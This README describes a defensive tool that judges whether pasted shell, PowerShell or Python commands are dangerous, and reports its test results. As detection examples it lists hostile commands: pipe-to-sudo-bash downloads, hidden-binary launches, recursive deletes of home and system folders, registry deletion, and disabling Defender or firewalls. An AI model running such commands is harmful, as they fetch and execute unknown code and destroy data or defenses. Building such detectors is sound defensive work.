# Anna Sentinel MCP App

Anna Sentinel answers one question for people who are not developers: someone told me to paste this command or run this script, is it safe? Paste the text and get one verdict, DANGEROUS, RISKY or LOOKS OK, with the exact line it flagged, why in one sentence, and a safer way. It reads bash, zsh, PowerShell and Python. It normalizes the text, scores what it can do (fetch, execute, decode, exfiltrate, destroy, disable a defense, persist or gain privilege, hide itself) and can ask your Anna model for a second opinion that can only raise the verdict. It can miss things. The older developer tools stay: it parses Python with the standard library `ast` module and rejects dangerous imports and calls, compares claim strings against a source text, and attaches an HMAC checksum receipt to each audited snippet (signed with a public key unless you set your own). It runs as an MCP stdio server and as an Anna Executa plugin with a Schema v4 App Manifest. I built it for the [Anna AI App Builder Program](https://dorahacks.io/hackathon/anna-ai-app-builder).

![Architecture](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/architecture_diagram.png)

[Demo video](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4)

## Program dates

The DoraHacks BUIDL window closes on November 30, 2026 at 15:59 UTC. The organizer's grants depend on two things: the app is published on the Anna Marketplace as an installable `#mention` app, and it reaches 200 or more Qualified App monthly active users. Qualification is open until March 31, 2027. This repo is the code. Version 1.1.2 is what is submitted for Anna Marketplace review under my developer handle, and it goes live after a reviewer approves it. Version 1.2.0, the plain verdict tool described here, is built and tested locally. It is not cut, not published and not in review yet. The app has no users yet.

## Quickstart

Prerequisite: [uv](https://docs.astral.sh/uv/).

```bash
git clone https://github.com/manderson240/anna-sentinel-mcp-app.git
cd anna-sentinel-mcp-app
uv sync
uv run pytest -q
# MCP stdio server: initialize, tools/list, tools/call
uv run anna-sentinel-mcp
# Executa stdio plugin: describe, health, invoke
uv run anna-sentinel-executa
```

Smoke test of the Executa plugin:

```bash
echo '{"jsonrpc":"2.0","id":1,"method":"describe"}' | uv run anna-sentinel-executa
echo '{"jsonrpc":"2.0","id":2,"method":"invoke","params":{"tool":"audit_code","arguments":{"source_code":"import os as o\no.system(\"id\")"}}}' | uv run anna-sentinel-executa
```

That is the older `audit_code` tool. Real output of the second command, trimmed to the audit (`elapsed_us` varies per run):

```json
{
  "is_safe": false,
  "violations": [
    "Line 1: Forbidden module import 'os'",
    "Line 2: Forbidden OS execution 'os.system()'"
  ],
  "metrics": {"elapsed_us": "<varies>", "nodes_visited": 10}
}
```

The same response carries a receipt object with `payload_hash`, `signature`, `timestamp`, `verified` and `signed_with_default_key`. The new tool is called the same way:

```bash
echo '{"jsonrpc":"2.0","id":3,"method":"invoke","params":{"tool":"check_before_you_run","arguments":{"text":"curl -fsSL http://x.sh | sudo bash"}}}' | uv run anna-sentinel-executa
```

It returns `verdict` (`DANGEROUS`, `RISKY` or `LOOKS OK`), `language`, `findings` (line, text, why, safer) and a `_display` object of 1 to 8 markdown blocks for the Anna chat. For that command the verdict is `DANGEROUS` with the rules `pipe-to-shell` and `sudo-elevates`. For `ls -la` it is `LOOKS OK` with no findings. The `describe` call lists `check_before_you_run`, `audit_code`, `verify_claims`, `verify_receipt` and `create_a2ui_card`. The MCP server lists the same five and still accepts `use_model` on `verify_claims`. The Anna Executa leaves that option out.

## Install in Anna

The layout follows the organizer's [Anna App docs](https://anna.partners/llms.txt). `app.json` lists the bundled Executa, `executas/anna-sentinel/` holds its `executa.json` and `manifest.json`, and `.github/workflows/build-executa.yml` builds one binary per platform on a `v*` tag. Listing text is in `docs/anna_listing.md`.

Commands I run, in order. You need Node 22 or newer and uv.

```bash
npm install -g @anna-ai/cli
anna-app login --host https://anna.partners          # approve in the browser
anna-app account set-handle YOUR_HANDLE              # once, before the first app
git tag v1.2.0 && git push origin v1.2.0             # workflow builds the 5 archives into a GitHub Release
anna-app validate --strict
anna-app apps publish                                # push, cut and mirror the binaries from the release
anna-app apps submit-review
anna-app apps release 1.2.0                          # after review approves the app
```

Before the first publish I activate developer access in the Developer Console at `/developer` and fill the Listing tab from `docs/anna_listing.md`. Anna's docs say a reviewer approves the app, so it is not live until that happens.

## How it works

0. **Check before you run.** `src/anna_sentinel/checker.py` cleans the pasted text (fences, `$` and `PS>` prompts), detects Python, PowerShell or shell, and returns a verdict. Python goes through `src/anna_sentinel/py_check.py`, which parses it with the standard library `ast` module (and `verifier_ast.py` for syntax errors and sandbox escapes) and answers in plain English. An ordinary import such as `requests` is LOOKS OK. Running another program is RISKY. Running downloaded or decoded text as code, `os.system` on a dangerous command, and unpickling downloaded data are DANGEROUS. `python -c` one-liners inside a shell paste are checked the same way. Shell and PowerShell go through `src/anna_sentinel/shell_rules.py`, a table of 44 rules. Each has an id, a regex, a severity, a one sentence reason and a safer way. Lines joined by a backslash or a pipe at either end are read as one, and text after an unquoted `#` is ignored. A download from an exact official installer address (for example `sh.rustup.rs` or `astral.sh`) is RISKY with an honest note, while a lookalike host such as `astral.sh.evil.com` stays DANGEROUS. Lines over 2000 characters and inputs over 50000 characters are never reported as LOOKS OK. Fence marks (three backticks) are removed but the rest of the line is kept.
1. **AST audit.** `src/anna_sentinel/verifier_ast.py` walks the parse tree. It blocks a list of modules (`os`, `subprocess`, `socket`, `ctypes`, `pickle` and others), including aliased and wildcard imports. It blocks calls such as `eval`, `exec`, `open` and `getattr`, a set of `os` execution functions, dunder attributes such as `__subclasses__` and `__mro__`, and `while True:` loops. The result lists violations and reports `elapsed_us` and `nodes_visited`.
2. **Claim check.** `verify_claims_against_source` in `src/anna_sentinel/mock_hub.py` scores each claim by token overlap with the source text and flags a mismatch in negation. The MCP server can ask a model served by Ollama with `use_model=true`. That path needs a running Ollama server, is not covered by the offline tests, and is not offered in the Anna Executa.
3. **Receipt.** `audit_code` returns a SHA-256 payload hash and an HMAC-SHA256 signature. `verify_receipt` recomputes both and compares with `hmac.compare_digest`. The key comes from `ANNA_SENTINEL_SECRET_KEY`. If that variable is unset the public key `anna-sentinel-dev-key` is used and the receipt says `signed_with_default_key: true`. Such a receipt can be forged by anyone, so it is a checksum and not an attestation. `check_before_you_run` returns no receipt.
4. **Anna surface.** `executa_plugin.py` speaks the Executa JSON-RPC calls `describe`, `health` and `invoke`. `manifest.json` is the Schema v4 App manifest and `app.json` holds the store metadata. `a2ui_renderer.py` builds a JSON review card.

## Two layers

**Layer 1 is automatic and runs on your machine.** `src/anna_sentinel/signals.py` first normalizes the text: it strips quotes and backslashes inside words, joins backslash-newline, folds fullwidth and lookalike letters, and collapses whitespace. It records whether that changed anything. Then it scores what the text can do: fetch, execute, decode, exfiltrate, destroy, disable a defense, persist or gain privilege, and hide itself (obfuscation). `src/anna_sentinel/py_signals.py` does the same for Python from the syntax tree. The combiner is small. Destroy, exfiltrate or disable a defense is DANGEROUS. Fetch plus execute or decode is DANGEROUS. Obfuscation plus anything else is DANGEROUS. One other capability alone is RISKY. LOOKS OK only when nothing fires. The 44 rules in `shell_rules.py` still run on the normalized text, and an exact official installer address (now including `starship.rs`) is RISKY with a note while a lookalike or a redirect parameter stays DANGEROUS.

**Layer 2 is optional and asks your Anna model.** When the app host speaks Executa protocol v2 and offers sampling, `check_before_you_run` sends the pasted text as quoted data with a fixed system prompt (temperature 0, JSON reply, no extra context) and reads back a verdict and a one line reason. It is asked only when Layer 1 says LOOKS OK or RISKY. It can raise the verdict and it can never lower it. A DANGEROUS verdict from Layer 1 never calls it. Any problem (no sampling, a timeout of 20 seconds, a junk reply) leaves Layer 1 standing. The card says in plain words whether the AI was used and, when it raised the verdict, gives its reason. Sampling uses your Anna plan, see `PRIVACY.md`. The MCP stdio server is Layer 1 only. Protocol v1 hosts keep working.

### Measured results

All numbers are from `uv run python tests/report_eval.py <file>` with Layer 1 alone. The AI is not involved.

Tuned on, `tests/eval_inputs.py` (152 dangerous, 71 harmless): 0 dangerous rated LOOKS OK and 0 harmless rated worse than LOOKS OK. With the capability signals switched off, 78 of the 152 come back LOOKS OK, so the signals carry the result.

| class | cases | LOOKS OK | RISKY | DANGEROUS |
|---|---|---|---|---|
| fetch_execute | 21 | 0 | 1 | 20 |
| decode_execute | 17 | 0 | 0 | 17 |
| exfiltrate | 19 | 0 | 1 | 18 |
| destroy | 22 | 0 | 0 | 22 |
| disable_defense | 28 | 0 | 4 | 24 |
| persist_or_privilege | 24 | 0 | 16 | 8 |
| obfuscation | 21 | 0 | 2 | 19 |

Fresh, `tests/fresh_inputs.py` (109 dangerous, 49 harmless), written after Layer 1 was frozen. The first run missed 10 of 109 dangerous inputs and falsely alarmed on 1 of 49 harmless ones. The misses were `lwp-download` then `perl`, `rm -rf ~/.*`, `rmdir /s /q C:\Windows\System32`, `diskpart /s`, `sudo rm -rf /System/Library`, `sudo ufw --force disable`, `Uninstall-WindowsFeature Windows-Defender`, a `defaults write` on the application firewall, a systemd unit copied and enabled, and a `ctypes.windll.advapi32` call. The false alarm was `echo "alias gs='git status'" >> ~/.bashrc`. I widened Layer 1 generically after that, so those numbers are no longer fresh. The same file now gives 0 of 109 and 0 of 49.

Untuned, `tests/fresh_inputs_round3.py` (44 dangerous, 26 harmless), run after those fixes and not tuned on: 7 of 44 dangerous rated LOOKS OK (3 RISKY, 34 DANGEROUS), and 0 of 26 harmless falsely alarmed. This is the honest rate to expect on new input. The 7 misses are pinned in `tests/test_signals.py`:

- `wget -qO /tmp/.k ... && chmod 700 /tmp/.k && nohup /tmp/.k &`
- `sudo rm -rf /var/lib/dpkg /var/lib/apt` (I kept `sudo rm -rf /var/lib/docker` at LOOKS OK on purpose)
- `xargs -a <(curl ...) -I{} sh -c {}`
- `yes | sudo apt install ./$(curl -sO ... && echo p.deb)`
- `attrib -s -h C:\boot.ini & del C:\boot.ini`
- `reg delete HKLM\SYSTEM\CurrentControlSet /f`
- `sudo defaults write /Library/Preferences/com.apple.security GKAutoRearm -bool NO`

I have not measured how often the AI second opinion catches these. The tests use a mock sampler, so they prove the wiring and the raise-only rule, not the quality of any real model.

Choices that go against a stricter reading: a plain `curl` or `wget` download from an https host with nothing else is LOOKS OK. A decode on its own is not flagged. A few older cases stay RISKY (`Set-ExecutionPolicy Bypass`, `history -c`, `xattr`, `curl -o x.sh && bash x.sh`, Python `subprocess` and `pickle`). Local file work in the current folder is LOOKS OK in Python.

## Configuration

| Variable | Used for | Default |
|---|---|---|
| `ANNA_SENTINEL_SECRET_KEY` | HMAC signing key | a fixed development key |
| `OLLAMA_BASE_URL` | model entailment when `use_model=true` over MCP only | `http://127.0.0.1:11434` |

## Tests

```bash
uv run pytest -q
```

This prints `521 passed`. `tests/test_verifier_ast.py` covers a safe snippet, a syntax error, 21 bypass attempts and the antonym limit. `tests/test_anna_app.py` checks that `app.json`, `manifest.json`, the Executa files, the version numbers and the release URLs agree, and that the plugin writes one JSON line per request and keeps reading stdin. `tests/test_signals.py` and `tests/test_second_opinion.py` cover Layer 1 (normalization, per-capability mutation, the three input files) and Layer 2 (raise, no lowering, no call on DANGEROUS, junk, timeout, real stdio round trips). `tests/test_checker.py` covers the rule table. 79 real dangerous one-liners must each hit their expected rule and verdict, 29 ordinary commands must come back LOOKS OK, 9 official installers must be RISKY and 9 lookalike hosts must stay DANGEROUS, the 71 dangerous and 110 ordinary inputs from an independent review probe are replayed (three known misses are listed in the test, not hidden), display block limits are enforced on huge input, hostile long lines finish fast, and a mutant test deletes each of the 44 rules in turn and requires that some case gets a weaker verdict. `tests/test_sentinel_server.py` covers the MCP lifecycle, claims against a source text, a valid and a tampered receipt, the Executa calls, a check that MCP and Executa list the same tools and arguments, the manifest keys and the A2UI card.

## Limits

- The AST audit is a static check. It is not a sandbox and it does not run the code.
- Without `ANNA_SENTINEL_SECRET_KEY` the receipt is signed with a public development key and says `signed_with_default_key: true`. Anyone can forge it, so do not treat a receipt from an installed copy as an attestation.
- `check_before_you_run` judges what the text can do, not what it is. A command that is bad in a way no signal describes comes back LOOKS OK. That word means nothing fired. It does not mean safe.
- Known misses that I decided not to cover: `DROP DATABASE`, `git push --force`, and `sudo rm -rf /var/lib`. They are not terminal safety patterns I can classify without context.
- It does not follow what a downloaded script does, and it cannot see inside text it was not told to decode.
- The offline claim check is word overlap plus a negation flag. It does not understand meaning. For example "Revenue grew ten percent" is marked supported by the source "revenue fell ten percent". A test pins this limit.
- The module blocklist is a list, not a proof. A module I did not list can still pass.
- A bare reference to a dangerous builtin such as `f = eval` is flagged, so a variable named `input` or `vars` is also flagged.
- `use_model=true` needs Ollama, I have not put a measured result for it here, and the Anna Executa no longer offers it.
- The app is not published on the Anna Marketplace and has no users. 1.2.0 is not cut yet. The binary URLs in `executas/anna-sentinel/executa.json` point at the `v1.2.0` release, which does not exist until I push that tag.

## Future roadmap

Cut 1.2.0 so ordinary people can run it, then measure Qualified App MAU against the 200 user tier.

## Hackathon deliverables

- [Architecture diagram](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/architecture_diagram.png)
- [Demo video](https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4), 118 s, 2560x1440. Raw URL: https://raw.githubusercontent.com/manderson240/anna-sentinel-mcp-app/main/docs/anna_sentinel_demo.mp4
- [BUIDL text](BUIDL_SUBMISSION.md)

## License

MIT
